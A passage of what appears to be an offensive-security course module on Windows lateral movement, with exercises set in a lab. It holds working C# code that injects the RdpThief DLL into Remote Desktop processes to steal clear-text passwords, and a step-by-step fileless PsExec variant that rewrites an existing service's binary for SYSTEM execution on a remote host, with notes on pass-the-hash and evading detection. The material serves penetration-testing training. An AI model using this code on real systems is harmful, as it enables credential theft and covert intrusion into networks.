        IntPtr hProcess = OpenProcess(0x001F0FFF, false, pid);
        IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, 0x1000, 0x3000, 0x40);
        IntPtr outSize;
        Boolean res = WriteProcessMemory(hProcess, addr, Encoding.Default.GetBytes(dllName), dllName.Length, out outSize);
        IntPtr loadLib = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
        IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, loadLib, addr, 0, IntPtr.Zero);
      }
    }
                   
    Thread.Sleep(1000);
  }
}
```
*Listing 27 - Injecting RdpThief into any spawned mstsc process*

Once we execute the updated C# console application, it will detect any running instances of `mstsc` and inject the RdpThief DLL into them before the user enters the credentials.

In this section, we have leveraged research that allows us to capture the clear text passwords used on a compromised workstation when a Remote Desktop instance is started.

#### Exercises
* Repeat the attack in this section and obtain clear text credentials.

---

## Fileless Lateral Movement

As mentioned previously, there are only a small number of lateral movement techniques available on a Windows system that do not rely on vulnerabilities. Some, like PsExec and DCOM, require that services and files are written on the target system. Other techniques, such as PSRemoting, require ports to be open in the firewall that are not always permitted by default.

In the following sections, we are going to discuss and implement a variant of PsExec that neither writes a file to disk nor creates an additional service to obtain code execution, both of which may aid in bypassing detection.

### Authentication and Execution Theory

Let's take some time to discuss how PsExec, a part of the Sysinternals suite, works. At a high level, PsExec authenticates to SMB on the target host and accesses the DCE/RPC interface. PsExec will use this interface to access the service control manager, create a new service, and execute it. As part of the attack, the binary that is executed by the service is copied to the target host.

In this section, we'll leverage an attack that operates in a similar way. However, we will execute our code without registering a new service and we'll use our previous tradecraft to do this without writing a file to disk.

This technique involves two main tasks. First, our code must authenticate to the target host. Following that, it must execute the desired code. Authentication to the DCE/RPC interface and the service control manager is handled by the unmanaged `OpenSCManagerW` API.

The function prototype of `OpenSCManagerW` is shown in Listing 28.

```c
SC_HANDLE OpenSCManagerW(
  LPCWSTR lpMachineName,
  LPCWSTR lpDatabaseName,
  DWORD   dwDesiredAccess
);
```
*Listing 28 - Function prototype for OpenSCManagerW*

To invoke `OpenSCManagerW`, we must supply the hostname of the target (`lpMachineName`) and the name of the database for the service control database (`lpDatabaseName`). Supplying a `null` value will use the default database. Finally, we must pass the desired access (`dwDesiredAccess`) to the service control manager.

The API is executed in the context of the access token of the executing thread, which means no password is required.

If authentication is successful, a handle is returned that is used to interact with the service control manager. PsExec performs the same actions when invoked, but then it calls `CreateServiceA` to set up a new service.

Our approach will be more subversive. We will instead use the `OpenService` API to open an existing service and invoke `ChangeServiceConfigA` to change the binary that the service executes.

This will not leave any service creation notifications and may evade detection. Once the service binary has been updated, we will issue a call to `StartServiceA`, which will execute the service binary and give us code execution on the remote machine.

Since we control the service binary, we can use a PowerShell download cradle to avoid saving a file to disk. If endpoint protections such as application whitelisting are in place, this approach may not be as straightforward and may require a bypass (such as the use of InstallUtil or an XSL transform).

It is worth noting that since the `OpenSCManagerW` authentication API executes in the context of the access token of the thread, it is very easy to pass the hash with this technique as well. We could simply use Mimikatz to launch the application with the `sekurlsa::pth` command.

Now that we understand the various techniques required, let's implement this in code.

### Implementing Fileless Lateral Movement in C#

To implement this, we'll begin by creating a new C# console application project. The first API we must call is `OpenSCManagerW`. The P/invoke implementation is shown in Listing 29.

```csharp
[DllImport("advapi32.dll", EntryPoint="OpenSCManagerW", ExactSpelling=true, CharSet=CharSet.Unicode, SetLastError=true)]
public static extern IntPtr OpenSCManager(string machineName, string databaseName, uint dwAccess);
```
*Listing 29 - P/invoke for OpenSCManagerW*

From our discussion of the function prototype of `OpenSCManagerW`, we know that the first argument is the hostname of the target machine, or `appsrv01` in our case. We'll set the second argument (the database name) to `null` and the third argument to the desired access right to the service control manager. We'll request `SC_MANAGER_ALL_ACCESS` (full access), which has a numerical value of `0xF003F`.

We can now create a proof of concept that will invoke the API and perform the authentication:

```csharp
using System;
using System.Runtime.InteropServices;

namespace lat
{
    class Program
    {
        [DllImport("advapi32.dll", EntryPoint="OpenSCManagerW", ExactSpelling=true, CharSet=CharSet.Unicode, SetLastError=true)]
        public static extern IntPtr OpenSCManager(string machineName, string databaseName, uint dwAccess);

        static void Main(string[] args)
        {
            String target = "appsrv01";
            
            IntPtr SCMHandle = OpenSCManager(target, null, 0xF003F);
        }       
    }
}
```
*Listing 30 - Initial proof of concept to authenticate*

Once the authentication is complete, we must open an existing service. To avoid any issues, we must select a service that is not vital to the function of the operating system and is not in use by default.

One candidate is `SensorService`, which manages various sensors. This service is present on both Windows 10 and Windows 2016/2019 by default but is not run automatically at boot.

The API we need to use is `OpenService`, which has the following function prototype:

```c
SC_HANDLE OpenServiceW(
  SC_HANDLE hSCManager,
  LPCWSTR   lpServiceName,
  DWORD     dwDesiredAccess
);
```
*Listing 31 - Function prototype for OpenServiceW*

As the first argument (`hSCManager`), we must supply the handle to the service control manager we received from `OpenSCManager`. The second parameter (`lpServiceName`) is the name of the service (`"SensorService"`) and the last argument (`dwDesiredAccess`) is the desired access to the service.

We can request full access (`SERVICE_ALL_ACCESS`), which has a numerical value of `0xF01FF`. To continue, we'll locate the P/invoke import for `OpenService` as shown in Listing 32.

```csharp
[DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Auto)]
static extern IntPtr OpenService(IntPtr hSCManager, string lpServiceName, uint dwDesiredAccess);
```
*Listing 32 - P/invoke for OpenService*

Now that the import is complete and we understand the arguments we need to pass, we can update the code to call `OpenService`:

```csharp
string ServiceName = "SensorService";
IntPtr schService = OpenService(SCMHandle, ServiceName, 0xF01FF);
```
*Listing 33 - Code to call OpenService*

After the `SensorService` service has been opened, we must change the service binary with the `ChangeServiceConfigA` API. The function prototype for this API is shown in Listing 34.

```c
BOOL ChangeServiceConfigA(
  SC_HANDLE hService,
  DWORD     dwServiceType,
  DWORD     dwStartType,
  DWORD     dwErrorControl,
  LPCSTR    lpBinaryPathName,
  LPCSTR    lpLoadOrderGroup,
  LPDWORD   lpdwTagId,
  LPCSTR    lpDependencies,
  LPCSTR    lpServiceStartName,
  LPCSTR    lpPassword,
  LPCSTR    lpDisplayName
);
```
*Listing 34 - Function prototype for ChangeServiceConfigA*

While the API accepts many arguments, we only need to specify some of them. The first (`hService`) is the handle to the service we obtained from calling `OpenService`. Next, `dwServiceType` allows us to specify the type of the service.

We only want to modify the service binary so we'll specify `SERVICE_NO_CHANGE` by its numerical value, `0xffffffff`.

We can modify the service start options through the third argument (`dwStartType`). Since we want to have the service start once we have modified the service binary, we'll set it to `SERVICE_DEMAND_START` (`0x3`). As the fourth argument, `dwErrorControl` will set the error action and we'll specify `SERVICE_NO_CHANGE` (`0`) to avoid modifying it.

The fifth argument (`lpBinaryPathName`) contains the path of the binary that the service will execute when started. This is what we want to update and as an initial proof of concept, we'll set this to `"notepad.exe"`.

The final six arguments are not relevant to us and we can set them to `null`. The final piece we need is the P/invoke import of `ChangeServiceConfig`:

```csharp
[DllImport("advapi32.dll", EntryPoint = "ChangeServiceConfig")]
[return: MarshalAs(UnmanagedType.Bool)]
public static extern bool ChangeServiceConfigA(IntPtr hService, uint dwServiceType, int dwStartType, int dwErrorControl, string lpBinaryPathName, string lpLoadOrderGroup, string lpdwTagId, string lpDependencies, string lpServiceStartName, string lpPassword, string lpDisplayName);
```
*Listing 35 - P/invoke for ChangeServiceConfig*

At this point, we can update our code to invoke the call with the discussed arguments:

```csharp
string payload = "notepad.exe";
bool bResult = ChangeServiceConfigA(schService, 0xffffffff, 3, 0, payload, null, null, null, null, null, null);
```
*Listing 36 - Code to call ChangeServiceConfig*

Once the proof of concept is compiled, we can execute it on the Windows 10 client in the context of the `dave` user. This will change the service binary of `SensorService` to `notepad.exe`. We can log in to `appsrv01` and verify this as shown in Figure 6 from the services manager.
<img width="405" height="266" alt="image" src="https://github.com/user-attachments/assets/07dfb14e-caac-4355-a069-2907dc34e96e" />

> *Figure 6: SensorService service binary is changed to notepad*

The final step is to start the service, which we can do through the `StartService` API. The function prototype for this API is relatively simple as shown in Listing 37.

```c
BOOL StartServiceA(
  SC_HANDLE hService,
  DWORD     dwNumServiceArgs,
  LPCSTR    *lpServiceArgVectors
);
```
*Listing 37 - Function prototype for StartService*

The first argument (`hService`) is the service handle created by `OpenService`. The third argument (`*lpServiceArgVectors`) is an array of strings that are passed as arguments to the service. We do not require any so we can set it to `null` and then set `dwNumServiceArgs`, which is the number of arguments, to `0` as well.

The P/invoke import for `StartService` is shown in Listing 38.

```csharp
[DllImport("advapi32", SetLastError=true)]
[return: MarshalAs(UnmanagedType.Bool)]
public static extern bool StartService(IntPtr hService, int dwNumServiceArgs, string[] lpServiceArgVectors);
```
*Listing 38 - P/invoke for StartService*

Finally, we'll add the code to invoke the API:

```csharp
bResult = StartService(schService, 0, null);
```
*Listing 39 - Code to call StartService*

Once this code has been added to the project, we can compile and execute it in the context of the `dave` user. On `appsrv01`, we find the Notepad process running as `SYSTEM`:
<img width="760" height="206" alt="image" src="https://github.com/user-attachments/assets/98785c78-94ac-47d9-847e-d2f6b1323650" />

> *Figure 7: Notepad started from SensorService service*

Since Notepad is not a service executable, the service control manager will terminate the process after a short period of time, but we have obtained the code execution we desire.

**SCShell**, which has been implemented in C#, C, and Python, takes this a bit farther and weaponizes this technique. It also uses the `QueryServiceConfig` API to detect the original service binary. After we have obtained code execution, SCShell will restore the service binary back to its original state to further aid evasion.

In this section, we have discussed and implemented a technique that expands on PsExec to provide lateral movement without creating a new service.

#### Exercises
* Repeat the steps in this section to implement the proof of concept that executes Notepad on `appsrv01`.
* Use the Python implementation of SCShell (`scshell.py`) to get code execution on `appsrv01` directly from Kali using only the NTLM hash of the `dave` user.

---

## Wrapping Up

In this module, we discussed many topics related to lateral movement in Windows.

We covered various techniques for abusing RDP in lateral movement both for GUI and console access and even over reverse proxies. We also discussed credential theft. Finally, we wrapped up with an in-depth discussion of PsExec and implemented a more stealthy version.
